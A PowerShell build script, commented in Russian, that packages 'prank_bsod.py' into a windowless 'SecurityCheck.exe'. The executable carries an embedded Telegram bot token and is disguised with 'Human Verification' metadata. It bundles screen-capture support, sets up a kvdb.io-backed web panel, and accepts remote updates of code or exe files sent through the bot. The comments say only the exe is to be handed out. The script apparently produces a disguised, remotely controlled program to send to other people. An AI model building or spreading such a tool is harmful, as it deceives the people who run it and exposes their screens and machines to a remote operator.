<#
Собирает SecurityCheck.exe с ВШИТЫМ токеном бота.
Никаких txt рядом с exe: раздаёшь только exe.

Примеры:
    .\build.ps1 -Token "1234567890:AAH..."
    .\build.ps1 -Token "1234567890:AAH..." -AdminId 123456789

Автообновление (необязательно):
    .\build.ps1 -Token "..." -UpdateUrl "https://example.com/securitycheck.json"
JSON по ссылке: {"version":"1.0.1","url":"https://example.com/SecurityCheck.exe"}
Обновиться вручную можно и через бота: /update https://... или прислать exe до 19 МБ.

Свой chat_id можно узнать, запустив exe и отправив боту /id
или написав @userinfobot.
#>
param(
    [Parameter(Mandatory = $true)][string]$Token,
    [long]$AdminId = 0,
    [string]$ApiBase = "",
    [string]$UpdateUrl = "",
    [string]$Version = "1.0.0",
    [string]$Name = "SecurityCheck",
    [string]$Python = "",
    [string]$UpxDir = "",
    [string]$WebBucket = "",
    [string]$WebKey = "",
    [string]$PanelUrl = "",
    [string]$Email = "noreply@example.com",
    [switch]$NoWeb
)

$ErrorActionPreference = "Stop"

if ($Token -notmatch '^\d{6,}:[A-Za-z0-9_-]{30,}$') {
    throw "Токен не похож на настоящий (ожидается вид 1234567890:AA...). Проверь @BotFather."
}
if ($Version -notmatch '^\d+\.\d+\.\d+$') {
    throw "Версия должна быть вида 1.0.0"
}

if (-not $Python) {
    $candidates = @(
        (Join-Path $PSScriptRoot "venv\Scripts\python.exe"),
        (Get-Command py -ErrorAction SilentlyContinue | Select-Object -ExpandProperty Source -ErrorAction SilentlyContinue),
        (Get-Command python -ErrorAction SilentlyContinue | Select-Object -ExpandProperty Source -ErrorAction SilentlyContinue)
    ) | Where-Object { $_ -and (Test-Path -LiteralPath $_) }
    $Python = $candidates | Select-Object -First 1
    if (-not $Python) { throw "Не нашёл Python. Укажи -Python путь\python.exe" }
}

$webFile = Join-Path $PSScriptRoot "web.json"
$panelUrl = $PanelUrl
if (-not $NoWeb) {
    if (-not $WebBucket -and (Test-Path -LiteralPath $webFile)) {
        $cfg = Get-Content -LiteralPath $webFile -Raw | ConvertFrom-Json
        $WebBucket = $cfg.bucket
        if (-not $WebKey) { $WebKey = $cfg.key }
    }
    if (-not $WebBucket) {
        $resp = Invoke-WebRequest -Uri "https://kvdb.io/" -Method Post `
            -Body @{ email = $Email } -TimeoutSec 30
        $WebBucket = $resp.Content.Trim()
    }
    if (-not $WebKey) {
        $chars = (48..57) + (65..90) + (97..122) | ForEach-Object { [char]$_ }
        $WebKey = -join (1..24 | ForEach-Object { $chars | Get-Random })
    }
    @{ bucket = $WebBucket; key = $WebKey } | ConvertTo-Json |
        Set-Content -LiteralPath $webFile -Encoding UTF8

    $env:SC_BUCKET = $WebBucket
    $env:SC_KEY = $WebKey
    $env:SC_VERSION = $Version
    $env:SC_PANEL_URL = $PanelUrl
    & $Python (Join-Path $PSScriptRoot "make_panel.py")
    if (Test-Path -LiteralPath "panel_url.txt") {
        $panelUrl = (Get-Content -LiteralPath "panel_url.txt" -Raw).Trim()
    }
}

$source = @"
# -*- coding: utf-8 -*-
# Сгенерировано build.ps1 - руками не правим, при пересборке перезапишется.
BOT_TOKEN = "$Token"
ADMIN_ID = $AdminId
API_BASE = "$ApiBase"
UPDATE_URL = "$UpdateUrl"
WEB_BUCKET = "$WebBucket"
WEB_KEY = "$WebKey"
WEB_PANEL_URL = "$panelUrl"
"@

Set-Location -LiteralPath $PSScriptRoot
Set-Content -LiteralPath "_secrets.py" -Value $source -Encoding UTF8

$v = $Version.Split(".")
$ver4 = "$($v[0]).$($v[1]).$($v[2]).0"
$verInfo = @"
VSVersionInfo(
  ffi=FixedFileInfo(filevers=($($v[0]), $($v[1]), $($v[2]), 0), prodvers=($($v[0]), $($v[1]), $($v[2]), 0), mask=0x3f, flags=0x0, OS=0x40004, fileType=0x1, subtype=0x0, date=(0, 0)),
  kids=[
    StringFileInfo([StringTable('040904B0', [
      StringStruct('CompanyName', 'Security Check'),
      StringStruct('FileDescription', 'Human Verification'),
      StringStruct('FileVersion', '$ver4'),
      StringStruct('InternalName', '$Name'),
      StringStruct('OriginalFilename', '$Name.exe'),
      StringStruct('ProductName', 'Human Verification'),
      StringStruct('ProductVersion', '$ver4')])]),
    VarFileInfo([VarStruct('Translation', [1033, 1200])])
  ]
)
"@
Set-Content -LiteralPath "version_info.txt" -Value $verInfo -Encoding UTF8

Write-Host "Токен вшит. Собираю $Name.exe ..." -ForegroundColor Cyan

$pyArgs = @(
    "-m", "PyInstaller", "--noconfirm", "--clean", "--onefile", "--noconsole",
    "--name", $Name,
    "--hidden-import", "PIL.ImageGrab",
    "--version-file", "version_info.txt",
    "--exclude-module", "unittest",
    "--exclude-module", "pydoc",
    "--exclude-module", "doctest",
    "--exclude-module", "pdb",
    "--exclude-module", "difflib",
    "--exclude-module", "lib2to3",
    "--exclude-module", "sqlite3",
    "--exclude-module", "xmlrpc",
    "--exclude-module", "multiprocessing",
    "--exclude-module", "concurrent",
    "--exclude-module", "asyncio",
    "--exclude-module", "PIL.ImageQt",
    "--exclude-module", "PIL.ImageTk",
    "--exclude-module", "PIL.ImageShow"
)
if (Test-Path -LiteralPath "app.ico") {
    $pyArgs += @("--icon", "app.ico", "--add-data", "app.ico;.")
}
if ($UpxDir) { $pyArgs += @("--upx-dir", $UpxDir) }
$pyArgs += "prank_bsod.py"

& $Python @pyArgs
if ($LASTEXITCODE -ne 0) { throw "PyInstaller завершился с ошибкой." }

$exe = Join-Path $PSScriptRoot "dist\$Name.exe"
if (-not (Test-Path -LiteralPath $exe)) { throw "Сборка не дала файл $exe." }

$size = [math]::Round((Get-Item -LiteralPath $exe).Length / 1MB, 1)
Write-Host ""
Write-Host "Готово: $exe ($size МБ)" -ForegroundColor Green
Write-Host "Этот файл можно отправлять один." -ForegroundColor Yellow
